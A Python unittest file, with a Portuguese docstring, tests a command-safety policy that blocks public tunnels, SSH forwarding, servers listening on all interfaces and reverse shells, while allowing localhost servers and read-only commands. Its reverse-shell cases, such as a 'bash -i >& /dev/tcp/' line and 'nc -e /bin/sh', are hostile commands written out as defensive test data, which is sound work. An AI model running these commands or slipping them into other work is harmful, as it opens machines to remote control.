"""Regressões 2026-12-22: exposição de rede/túnel/shell remoto.

Sonda local provou que passavam sem aprovação: túnel público
("ngrok http", "cloudflared tunnel --url", "lt --port", "bore local",
"tailscale funnel/serve"), túnel/proxy via ssh ("ssh -R/-L/-D"),
servidor em todas as interfaces ("python3 -m http.server" sem
--bind local, "--host 0.0.0.0", "php -S 0.0.0.0:...") e shell
reverso ("nc -e", "socat ... EXEC:", "/dev/tcp/"). Servidor só em
localhost e leitura seguem permitidos. Tudo local, sem rede, só
nomes fictícios.
"""
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from lume_fabrica.security import PolicyError, assert_command_safe


class ComandoExposicaoRedeTest(unittest.TestCase):
    def test_tunel_publico_bloqueado(self):
        for command in (
            "ngrok http 3000",
            "ngrok tcp 22",
            "cloudflared tunnel --url http://localhost:3000",
            "lt --port 3000",
            "localtunnel --port 3000",
            "bore local 3000 --to bore.exemplo.invalid",
            "tailscale funnel 3000",
            "tailscale serve 3000",
        ):
            with self.subTest(command=command):
                with self.assertRaises(PolicyError):
                    assert_command_safe(command)

    def test_tunel_ssh_bloqueado(self):
        for command in (
            "ssh -R 8080:localhost:3000 user@host-exemplo",
            "ssh -L 8080:localhost:3000 user@host-exemplo",
            "ssh -D 1080 user@host-exemplo",
            "ssh -N -R 8080:localhost:3000 user@host-exemplo",
        ):
            with self.subTest(command=command):
                with self.assertRaises(PolicyError):
                    assert_command_safe(command)

    def test_servidor_todas_interfaces_bloqueado(self):
        for command in (
            "python3 -m http.server 8000",
            "python3 -m http.server 8000 --bind 0.0.0.0",
            "php -S 0.0.0.0:8000",
            "npx vite --host 0.0.0.0",
            "npm run dev -- --host 0.0.0.0",
            "npx serve -l tcp://0.0.0.0:3000",
        ):
            with self.subTest(command=command):
                with self.assertRaises(PolicyError):
                    assert_command_safe(command)

    def test_shell_reverso_bloqueado(self):
        for command in (
            "nc -l -p 4444 -e /bin/sh",
            "ncat --exec /bin/sh -l 4444",
            "socat TCP-LISTEN:4444 EXEC:/bin/sh",
            "bash -i >& /dev/tcp/host-exemplo/4444 0>&1",
        ):
            with self.subTest(command=command):
                with self.assertRaises(PolicyError):
                    assert_command_safe(command)

    def test_localhost_e_leitura_permitidos(self):
        for command in (
            "python3 -m http.server 8000 --bind 127.0.0.1",
            "python3 -m http.server 8000 --bind localhost",
            "php -S 127.0.0.1:8000",
            "npx vite --host 127.0.0.1",
            "npm run dev -- --host localhost",
            "ssh user@host-exemplo",
            "ssh -l user host-exemplo",
            "ssh -V",
            "ngrok --help",
            "cloudflared --version",
            "tailscale status",
            "tailscale serve status",
            "nc -vz host-exemplo 443",
        ):
            with self.subTest(command=command):
                assert_command_safe(command)

    def test_perigoso_bloqueado_sem_valvula_aprovado(self):
        with self.assertRaises(PolicyError):
            assert_command_safe("ngrok http 3000")
        with self.assertRaises(PolicyError):
            assert_command_safe("python3 -m http.server 8000")


if __name__ == "__main__":
    unittest.main()
